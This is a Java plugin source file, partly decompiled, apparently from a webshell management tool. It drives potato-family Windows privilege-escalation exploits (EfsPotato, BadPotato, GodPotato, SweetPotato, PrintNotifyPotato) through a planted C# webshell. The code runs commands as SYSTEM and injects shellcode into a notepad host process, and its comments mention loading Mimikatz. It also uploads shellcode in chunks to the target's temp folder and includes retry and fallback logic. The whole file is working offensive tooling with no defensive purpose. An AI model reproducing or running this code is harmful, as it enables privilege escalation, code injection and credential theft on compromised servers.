//
// Source code recreated from a .class file by IntelliJ IDEA
// (powered by FernFlower decompiler)
//

package shells.plugins.csharp;

import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.ui.component.dialog.GOptionPane;
import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.util.Locale;
import java.util.UUID;

import shells.plugins.PluginInfo;
import util.Log;
import util.functions;
import util.http.ReqParameter;

@PluginAnnotation(
        payloadName = "CSharpDynamicPayload",
        Name = "TH_TOOLS",
        DisplayName = "TH_TOOLS"
)
public class TH_TOOLS extends shells.plugins.generic.TH_TOOLS {
    /** 非 EfsPotato 模块只能内联收 shellcode；超过这个体积才退回 memfile 路线。 */
    private static final int MAX_INLINE_POTATO_SHELLCODE = 4 * 1024 * 1024;

    /** shell env: 起宿主进程失败后是否自动改用 EfsPotato 重试（默认 false，避免 lsarpc 卡超时）。 */
    public static final String ENV_TH_TOOLS_EFS_FALLBACK = "TH_TOOLS_EFS_FALLBACK";

    public TH_TOOLS() {
    }





    public boolean load() {
        if (!this.loadState) {
            try {
                InputStream inputStream = this.getClass().getResourceAsStream("assets/AsmLoader.dll");
                byte[] data = functions.readInputStream(inputStream);
                inputStream.close();
                if (this.payload.include("AsmLoader.Run", data)) {
                    this.loadState = true;
                    GOptionPane.showMessageDialog(this.corePanel, "Load success", "提示", 1);
                } else {
                    GOptionPane.showMessageDialog(this.corePanel, "Load fail", "提示", 2);
                }
            } catch (Exception var3) {
                Log.error(var3);
                GOptionPane.showMessageDialog(this.corePanel, var3.getMessage(), "提示", 2);
            }
        }

        return this.loadState;
    }

    public String getClassName() {
        return "AsmLoader.Run";
    }

    public byte[] ExeCuteCmd() {
        PluginInfo pluginInfo = this.SearchPluginByName(this.CurrentPlugin);
        byte[] result;
        ReqParameter parameter;
        if (pluginInfo.getDisplayName().equals("EfsPotato")) {
            parameter = new ReqParameter();
            parameter.add("pipe", "lsarpc");
            parameter.add("exploitMethod", "EfsRpcOpenFileRaw");
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("readWait", Integer.toString(5000));
            result = this.payload.evalFunc(pluginInfo.getPluginName(), "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("BadPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            result = this.payload.evalFunc("BadPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("GodPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            result = this.payload.evalFunc("GodPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("SweetPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("clsid", "4991D34B-80A1-4291-83B6-3328366B9097");
            result = this.payload.evalFunc("SweetPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("PrintNotifyPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            result = this.payload.evalFunc("PrintNotifyPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("McpManagementPotato")) {
            try {
                result = this.runNetPe(functions.base64EncodeToString(this.Excute_cmd.getBytes()), this.getPluginByte(), 7000, this.textArea_CmdResult.getPrintStream());
                return result;
            } catch (Exception var4) {
                return var4.getMessage().getBytes();
            }
        } else {
            return null;
        }
    }

    public byte[] ExeCuteShellcode() {
        if (this.shellcodeHex == null || this.shellcodeHex.length() == 0 || this.shellcodeHex.equals("")) {
            this.shellcodeHex = this.TextArea_shellcode.getText().trim();
        }

        PluginInfo pluginInfo = this.SearchPluginByName(this.CurrentPlugin);
        ReqParameter parameter;
        byte[] result;
        if (pluginInfo.getDisplayName().equals("EfsPotato")) {
            parameter = new ReqParameter();
            parameter.add("pipe", "lsarpc");
            parameter.add("exploitMethod", "EfsRpcOpenFileRaw");
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("shellcode", functions.hexToByte(this.shellcodeHex));
            parameter.add("readWait", Integer.toString(0));
            result = this.payload.evalFunc("EfsPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("BadPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("shellcode", functions.hexToByte(this.shellcodeHex));
            result = this.payload.evalFunc("BadPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("GodPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("shellcode", functions.hexToByte(this.shellcodeHex));
            result = this.payload.evalFunc("GodPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("SweetPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("shellcode", functions.hexToByte(this.shellcodeHex));
            parameter.add("clsid", "4991D34B-80A1-4291-83B6-3328366B9097");
            result = this.payload.evalFunc("SweetPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("PrintNotifyPotato")) {
            parameter = new ReqParameter();
            parameter.add("cmd", this.Excute_cmd);
            parameter.add("shellcode", functions.hexToByte(this.shellcodeHex));
            result = this.payload.evalFunc("PrintNotifyPotato.Run", "run", parameter);
            return result;
        } else if (pluginInfo.getDisplayName().equals("McpManagementPotato")) {
            try {
                String shellcodeb64 = functions.base64EncodeToString(functions.hexToByte(this.shellcodeHex));
                String filename = functions.getRandomString(5) + ".bin";
                filename = "C:\\Windows\\Temp\\" + filename;
                if (!this.shellEntity.getFrame().getShellFileManager().uploadBigFile(filename, "bin", new ByteArrayInputStream(shellcodeb64.getBytes()))) {
                    GOptionPane.showMessageDialog(this.corePanel, "Shellcode上传失败!", "提示", 2);
                }

                String arg = functions.base64EncodeToString(this.Excute_cmd.getBytes()) + " " + functions.base64EncodeToString(filename.getBytes());
                result = this.runNetPe(arg, this.getPluginByte(), 3000, this.textArea_CmdResult.getPrintStream());
                this.payload.deleteFile(filename);
                return result;
            } catch (Exception var6) {
                return var6.getMessage().getBytes();
            }
        } else {
            return null;
        }
    }

    public boolean loadPlugin(String PluginName) {
        PluginInfo pluginInfos = this.SearchPluginByName(PluginName);
        if (pluginInfos == null) {
            return false;
        }
        Boolean PluginLoadState = pluginInfos.getLoadState();
        if (!PluginLoadState) {
            try {
                if (pluginInfos.getLoadType() == 1) {
                    byte[] binCode = this.getPluginByte();
                    PluginLoadState = this.payload.include(pluginInfos.getPluginName(), binCode);
                } else if (pluginInfos.getLoadType() == 2) {
                    PluginLoadState = true;
                }

                this.SetPluginLoadStateByName(PluginName, PluginLoadState);
            } catch (Exception var6) {
                Log.error(var6);
            }
        }

        return PluginLoadState;
    }

    protected PluginInfo[] InitPlugInfo() {
        PluginInfo[] pluginInfos = new PluginInfo[]{new PluginInfo("EfsPotato.Run", "EfsPotato", 1), new PluginInfo("BadPotato.Run", "BadPotato", 1), new PluginInfo("GodPotato.Run", "GodPotato", 1), new PluginInfo("SweetPotato.Run", "SweetPotato", 1), new PluginInfo("PrintNotifyPotato.Run", "PrintNotifyPotato", 1), new PluginInfo("McpManagementPotato.Run", "McpManagementPotato", 2)};
        return pluginInfos;
    }

    protected byte[] getPluginByte() {
        InputStream inputStream = this.getClass().getResourceAsStream(String.format("assets/TH_TOOLS/%s.dll", this.CurrentPlugin));
        return functions.readInputStreamAutoClose(inputStream);
    }

    /**
     * 提权注入宿主进程：TH_TOOLS 提权成功后，其他内存加载（Mimikatz / 内存加载等）
     * 改走 potato（EfsPotato 等）以 SYSTEM 起宿主进程并注入 shellcode，
     * 不再由 AsmLoader 在 AppPool 令牌下 CreateProcessA（那样会 errcode:5）。
     *
     * @param commandLine 宿主进程命令行（空则默认 notepad；含 WerFault 时替换为 notepad 防止快速退出）
     * @param shellcode   与宿主进程位数一致的 shellcode
     */
    public static byte[] runElevatedShellcode(ShellEntity shellEntity, String commandLine, byte[] shellcode, int readWait) throws Exception {
        if (shellEntity == null || shellcode == null || shellcode.length == 0) {
            throw new IllegalArgumentException("shellEntity/shellcode is null");
        }
        Payload payload = shellEntity.getPayloadModule();
        String potato = shellEntity.getEnv(ENV_TH_TOOLS_POTATO_PLUGIN, "EfsPotato");
        if (potato == null || potato.trim().isEmpty() || "McpManagementPotato".equals(potato)) {
            // McpManagementPotato 不支持内联 shellcode 提权注入，直接用 EfsPotato
            potato = "EfsPotato";
        }
        String host = resolveHost(payload, commandLine);
        int wait = readWait > 0 ? readWait : 15000;

        // TH_TOOLS 里只有 EfsPotato.Run 会读 memfile（sessionTable[memfile]），
        // BadPotato/SweetPotato/GodPotato/PrintNotifyPotato 都只读内联 shellcode。
        // 它们走 memfile 会把 shellcode 静默丢掉、退化成 cmd 模式起进程，所以
        // invokePotato 对它们始终内联传 shellcode；只有大到请求体放不下时，
        // 才退回支持 memfile 的 EfsPotato。
        if (!"EfsPotato".equals(potato) && shellcode.length > MAX_INLINE_POTATO_SHELLCODE) {
            Log.log("[TH_TOOLS] shellcode " + shellcode.length + "B 过大不适合内联，改用 EfsPotato(memfile)");
            potato = "EfsPotato";
        }

        byte[] result = invokePotato(shellEntity, potato, host, shellcode, wait);
        if (!"EfsPotato".equals(potato)) {
            // 内联 shellcode 是一整个大 POST（mimikatz 1.3MB+），公网网关偶发丢响应，
            // evalFunc 直接返回 null；这属于传输抖动，不等于注入失败，先把同一次请求重试掉。
            if (result == null || result.length == 0) {
                Log.log("[TH_TOOLS] " + potato + " 内联请求空响应，重试一次");
                try {
                    Thread.sleep(800L);
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                }
                result = invokePotato(shellEntity, potato, host, shellcode, wait);
            }
            if (isSpawnFailure(result)) {
                String firstLine = summarizeFailure(result);
                // EfsPotato 兜底默认关闭：目标 lsarpc 不通时它要卡几十秒到超时，
                // 而失败结果和直接报错一样（都是起不来进程），用户只觉得“点一下卡死”。
                // 需要时在 shell env 里设 TH_TOOLS_EFS_FALLBACK=true 再打开。
                boolean allowFallback = Boolean.parseBoolean(
                        shellEntity.getEnv(ENV_TH_TOOLS_EFS_FALLBACK, "false"));
                if (allowFallback) {
                    Log.log("[TH_TOOLS] " + potato + " 起宿主进程失败，改用 EfsPotato 重试；首行=" + firstLine);
                    result = invokePotato(shellEntity, "EfsPotato", host, shellcode, wait);
                } else {
                    Log.log("[TH_TOOLS] " + potato + " 起宿主进程失败，跳过 EfsPotato 兜底"
                            + "（TH_TOOLS_EFS_FALLBACK=true 可开启）；首行=" + firstLine);
                }
            }
        }
        return result;
    }

    private static String resolveHost(Payload payload, String commandLine) {
        String archHost = payload.isX64() ? "C:\\Windows\\System32\\notepad.exe" : "C:\\Windows\\SysWOW64\\notepad.exe";
        String host = commandLine == null ? "" : commandLine.trim();
        if (host.isEmpty()) {
            return archHost;
        }
        int idx = host.toLowerCase(Locale.ENGLISH).indexOf("werfault.exe");
        if (idx >= 0) {
            // WerFault 启动后很快退出，注入宿主换成 notepad，保留原参数
            host = archHost + host.substring(idx + "werfault.exe".length());
        }
        return host;
    }

    private static byte[] invokePotato(ShellEntity shellEntity, String potato, String host, byte[] shellcode, int readWait) throws Exception {
        Payload payload = shellEntity.getPayloadModule();
        InputStream inputStream = TH_TOOLS.class.getResourceAsStream(String.format("assets/TH_TOOLS/%s.dll", potato));
        if (inputStream == null) {
            throw new IllegalStateException("potato asset not found: " + potato);
        }
        byte[] module = functions.readInputStreamAutoClose(inputStream);
        String moduleName = potato + ".Run";
        if (!payload.include(moduleName, module)) {
            Log.log("[TH_TOOLS] include " + moduleName + " returned false, try eval anyway");
        }

        ReqParameter parameter = new ReqParameter();
        parameter.add("cmd", host);
        parameter.add("readWait", Integer.toString(readWait));
        int once = shellEntity.getOnceBigFileUploadByteNum();
        // 只有 EfsPotato.Run 会读 memfile；其余模块（BadPotato/SweetPotato/
        // GodPotato/PrintNotifyPotato）只读内联 shellcode 参数，传 memfile
        // 会被静默丢弃，于是它们只起 cmd、不做注入。
        if (once > 0 && shellcode.length > once && "EfsPotato".equals(potato)) {
            String memFile = "mem://" + UUID.randomUUID().toString();
            for (int off = 0; off < shellcode.length; off += once) {
                byte[] chunk = java.util.Arrays.copyOfRange(shellcode, off, Math.min(off + once, shellcode.length));
                String ret = null;
                // 大报文偶发丢响应（返回 null/空串），同一 offset 幂等，重试即可
                for (int attempt = 1; attempt <= 3 && !"ok".equals(ret); attempt++) {
                    ret = payload.bigFileUpload(memFile, (long) off, chunk);
                    if (!"ok".equals(ret) && attempt < 3) {
                        Log.log("[TH_TOOLS] shellcode 分片 offset=" + off + " 第 " + attempt + " 次失败，重试");
                        try {
                            Thread.sleep(700L * attempt);
                        } catch (InterruptedException ie) {
                            Thread.currentThread().interrupt();
                            break;
                        }
                    }
                }
                if (!"ok".equals(ret)) {
                    throw new IllegalStateException("shellcode 分片上传失败: " + memFile + " offset " + off);
                }
            }
            parameter.add("memfile", memFile);
        } else {
            parameter.add("shellcode", shellcode);
        }
        if ("EfsPotato".equals(potato)) {
            parameter.add("pipe", "lsarpc");
            parameter.add("exploitMethod", "EfsRpcOpenFileRaw");
        } else if ("SweetPotato".equals(potato)) {
            parameter.add("clsid", "4991D34B-80A1-4291-83B6-3328366B9097");
        }
        return payload.evalFunc(moduleName, "run", parameter);
    }

    @Override
    protected byte[] invokeElevatedShellcodePlugin(String plugin, String targetExe, byte[] rawPayloadBytes,
                                                   java.io.PrintStream ps, StringBuilder log,
                                                   java.util.function.BiConsumer<Integer, String> progressSink) throws Exception {
        if ("McpManagementPotato".equals(plugin)) {
            return super.invokeElevatedShellcodePlugin(plugin, targetExe, rawPayloadBytes, ps, log, progressSink);
        }
        byte[] shellcode = convertPayloadToShellcode(rawPayloadBytes, "", true, ps);
        if (Thread.currentThread().isInterrupted()) {
            throw new InterruptedException("任务已取消");
        }
        log.append(String.format("[INFO] 正在通过 %s.Run (C# 原生提权注入) 执行目标 %s ...\n", plugin, targetExe));
        emitThProgress(progressSink, 55, log.toString());
        return invokePotato(this.shellEntity, plugin, targetExe, shellcode, 7000);
    }

    /** 取返回文本里第一条非空行（最多 160 字符），用于日志定位 potato 失败原因。 */
    private static String summarizeFailure(byte[] result) {
        if (result == null) {
            return "(null)";
        }
        if (result.length == 0) {
            return "(empty)";
        }
        String text;
        try {
            text = new String(result, "GBK");
        } catch (Exception e) {
            text = new String(result);
        }
        String flat = text.replace("\r", "").replace("\n", " | ").trim();
        if (flat.length() > 600) {
            flat = flat.substring(flat.length() - 600);
        }
        return flat.isEmpty() ? "(blank)" : flat;
    }

    private static boolean isSpawnFailure(byte[] result) {
        if (result == null || result.length == 0) {
            return true;
        }
        String text;
        try {
            text = new String(result, "GBK");
        } catch (Exception e) {
            text = new String(result);
        }
        return text.contains("CreateProcessWithTokenW fail")
                || text.contains("CreateProcessAsUser create fail")
                || text.contains("Cannot create process")
                || text.contains("cannot create process")
                || text.contains("拒绝访问");
    }
}
